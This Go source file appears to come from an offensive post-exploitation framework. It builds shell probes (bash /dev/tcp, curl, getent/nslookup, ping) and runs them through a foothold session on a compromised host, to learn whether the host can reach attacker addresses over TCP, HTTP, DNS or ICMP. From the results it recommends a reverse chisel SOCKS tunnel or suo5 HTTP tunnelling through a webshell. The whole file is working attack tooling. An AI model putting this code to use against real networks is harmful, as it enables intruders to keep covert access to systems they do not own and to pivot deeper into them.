// probe.go 是隧道选型探针：经立足点会话在目标侧实测 TCP/HTTP/DNS 出网，
// 用确定性哨兵解析回显。TCP 探针是三态判定：connect 成功或快速 RST(refused)
// 都算路径可达（隧道监听该口即可回连），超时才是 filtered。
package tunnel

import (
	"context"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"

	"github.com/3169417664/kaiyang/session"
)

// ProbeTimeout 是单条探针命令的目标侧超时。
const ProbeTimeout = 20 * time.Second

// TCPState 是 TCP 探针的三态结论。
type TCPState string

const (
	TCPConnected TCPState = "connected"
	TCPRefused   TCPState = "refused" // 路径通、暂无监听
	TCPFiltered  TCPState = "filtered"
	TCPFail      TCPState = "fail"
)

// ProbeResult 是一条探针的证据。
type ProbeResult struct {
	Name   string `json:"name"`
	Kind   string `json:"kind"`
	Target string `json:"target"`
	OK     bool   `json:"ok"`
	State  string `json:"state,omitempty"`
	Detail string `json:"detail"`
}

// ProbeReport 是结构化出网报告。
type ProbeReport struct {
	SessionID int64         `json:"session_id"`
	Results   []ProbeResult `json:"results"`
}

// OKKind 返回某类探针是否有通的。
func (r *ProbeReport) OKKind(kind string) bool {
	for _, p := range r.Results {
		if p.Kind == kind && p.OK {
			return true
		}
	}
	return false
}

// FirstOKPort 返回首个 TCP 探通的对端端口。
func (r *ProbeReport) FirstOKPort() int {
	for _, p := range r.Results {
		if p.Kind != "tcp" || !p.OK {
			continue
		}
		if _, port, err := net.SplitHostPort(p.Target); err == nil {
			if n, err := strconv.Atoi(port); err == nil {
				return n
			}
		}
	}
	return 0
}

// ProbeCmd 组装一条带确定性哨兵的探针命令（纯函数）。
func ProbeCmd(kind, tag, target string) string {
	ok := "KAIYANG_" + tag + "_OK"
	fail := "KAIYANG_" + tag + "_FAIL"
	host, port, _ := net.SplitHostPort(target)
	switch kind {
	case "tcp":
		return fmt.Sprintf(`out=$(timeout 6 bash -c '</dev/tcp/%s/%s' 2>&1); rc=$?; `+
			`if [ $rc -eq 0 ]; then echo %s; `+
			`elif [ $rc -eq 124 ]; then echo %s_FILTERED; `+
			`elif echo "$out" | grep -qiE 'refused|拒绝'; then echo %s_REFUSED; `+
			`else echo %s_FAIL; fi`,
			host, port, ok, ok, ok, ok)
	case "http":
		return fmt.Sprintf(`code=$(curl -s -o /dev/null -m 8 -w '%%{http_code}' http://%s/ 2>/dev/null); `+
			`if [ -n "$code" ] && [ "$code" != "000" ]; then echo %s_$code; else echo %s; fi`,
			target, ok, fail)
	case "dns":
		return fmt.Sprintf(`(getent hosts %s 2>/dev/null || nslookup %s 2>/dev/null) | grep -q . && echo %s || echo %s`,
			target, target, ok, fail)
	case "icmp":
		return fmt.Sprintf(`ping -c 1 -W 2 %s >/dev/null 2>&1 && echo %s || echo %s`, target, ok, fail)
	}
	return "echo " + fail
}

// ParseProbeOutput 解析探针回显：只认 KAIYANG_<TAG>_OK / _FAIL 哨兵。
func ParseProbeOutput(tag, out string) (ok, found bool) {
	if strings.Contains(out, "KAIYANG_"+tag+"_OK") {
		return true, true
	}
	if strings.Contains(out, "KAIYANG_"+tag+"_FAIL") {
		return false, true
	}
	return false, false
}

// ParseTCPOutput 解析 TCP 探针回显为三态。带后缀标记必须先于裸 _OK/_FAIL 匹配。
func ParseTCPOutput(tag, out string) (state TCPState, found bool) {
	base := "KAIYANG_" + tag + "_OK"
	switch {
	case strings.Contains(out, base+"_REFUSED"):
		return TCPRefused, true
	case strings.Contains(out, base+"_FILTERED"):
		return TCPFiltered, true
	case strings.Contains(out, base+"_FAIL"):
		return TCPFail, true
	case strings.Contains(out, base):
		return TCPConnected, true
	}
	return TCPFail, false
}

// ProbeAddrs 组装 TCP 探测目标：常用口 443/80/53 加隧道端口池起止采样。
// poolRange 非法时忽略池采样。纯函数。
func ProbeAddrs(host, poolRange string) []string {
	ports := []int{443, 80, 53}
	if lo, hi, err := ParsePortRange(poolRange); err == nil {
		ports = append(ports, lo)
		if hi != lo {
			ports = append(ports, hi)
		}
	}
	seen := map[int]bool{}
	out := make([]string, 0, len(ports))
	for _, p := range ports {
		if seen[p] {
			continue
		}
		seen[p] = true
		out = append(out, net.JoinHostPort(host, strconv.Itoa(p)))
	}
	return out
}

func detailOf(out string) string {
	out = strings.TrimSpace(out)
	const max = 200
	if len(out) > max {
		out = out[:max] + "…"
	}
	return out
}

// Probe 经会话在目标侧执行出网探针。单针失败不中断。
func Probe(ctx context.Context, sess session.Session, attackAddrs []string, icmp bool) (*ProbeReport, error) {
	rep := &ProbeReport{SessionID: sess.ID()}
	run := func(kind, tag, target string) {
		stdout, _, err := sess.Exec(ctx, ProbeCmd(kind, tag, target), ProbeTimeout)
		res := ProbeResult{Name: strings.ToLower(tag), Kind: kind, Target: target}
		if err != nil {
			res.Detail = "会话执行失败: " + err.Error()
		} else if kind == "tcp" {
			state, found := ParseTCPOutput(tag, stdout)
			res.State = string(state)
			res.OK = state == TCPConnected || state == TCPRefused
			res.Detail = detailOf(stdout)
			if !found {
				res.Detail = "未找到探针哨兵（通道异常/输出污染）: " + res.Detail
			}
		} else {
			ok, found := ParseProbeOutput(tag, stdout)
			res.OK = ok
			res.Detail = detailOf(stdout)
			if !found {
				res.Detail = "未找到探针哨兵（通道异常/输出污染）: " + res.Detail
			}
		}
		rep.Results = append(rep.Results, res)
	}
	for i, addr := range attackAddrs {
		run("tcp", "TCP_"+strconv.Itoa(i+1), addr)
	}
	for i, addr := range attackAddrs {
		run("http", "HTTP_"+strconv.Itoa(i+1), addr)
	}
	dnsHost := ""
	if len(attackAddrs) > 0 {
		dnsHost, _, _ = net.SplitHostPort(attackAddrs[0])
	}
	if dnsHost == "" || net.ParseIP(dnsHost) != nil {
		dnsHost = "www.baidu.com"
	}
	run("dns", "DNS", dnsHost)
	if icmp {
		icmpHost := dnsHost
		if net.ParseIP(icmpHost) == nil {
			icmpHost = "223.5.5.5"
		}
		run("icmp", "ICMP", icmpHost)
	}
	return rep, nil
}

// 证据分档。
const (
	GradeTCPEgress = "tcp_egress"
	GradeHTTPOnly  = "http_only"
	GradeDNSOnly   = "dns_only"
	GradeICMPOnly  = "icmp_only"
	GradeIsolated  = "isolated"
)

// Conclusion 是证据分档选型结论。
type Conclusion struct {
	Grade            string `json:"grade"`
	Feasible         bool   `json:"feasible"`
	SuggestedPort    int    `json:"suggested_port,omitempty"`
	SuggestedAdapter string `json:"suggested_adapter"`
	Recommendation   string `json:"recommendation"`
}

// Conclude 证据分档选型（纯函数）。
func Conclude(rep *ProbeReport) Conclusion {
	if rep.OKKind("tcp") {
		return Conclusion{
			Grade: GradeTCPEgress, Feasible: true, SuggestedPort: rep.FirstOKPort(),
			SuggestedAdapter: AdapterChisel,
			Recommendation:   "目标可 TCP 出网（connect 或 refused 均算路径可达）：建反向 socks 隧道（adapter=chisel kind=socks）。",
		}
	}
	if rep.OKKind("http") {
		return Conclusion{
			Grade: GradeHTTPOnly, Feasible: true, SuggestedAdapter: AdapterSuo5,
			Recommendation: "仅 HTTP 出网：优先 adapter=suo5（HTTP 隧道，不依赖目标出网）；chisel 可尝试 WebSocket over 443。",
		}
	}
	if rep.OKKind("dns") {
		return Conclusion{
			Grade: GradeDNSOnly, SuggestedAdapter: AdapterSuo5,
			Recommendation: "仅 DNS 出网：数据隧道走 suo5；DNS 只适合低频命令通道。",
		}
	}
	if rep.OKKind("icmp") {
		return Conclusion{
			Grade: GradeICMPOnly, SuggestedAdapter: AdapterSuo5,
			Recommendation: "仅 ICMP 可达：数据隧道走 suo5。",
		}
	}
	return Conclusion{
		Grade: GradeIsolated, SuggestedAdapter: AdapterSuo5,
		Recommendation: "四层探针全断：反向 chisel 不可行；若 webshell 会话可用，改用 adapter=suo5。",
	}
}
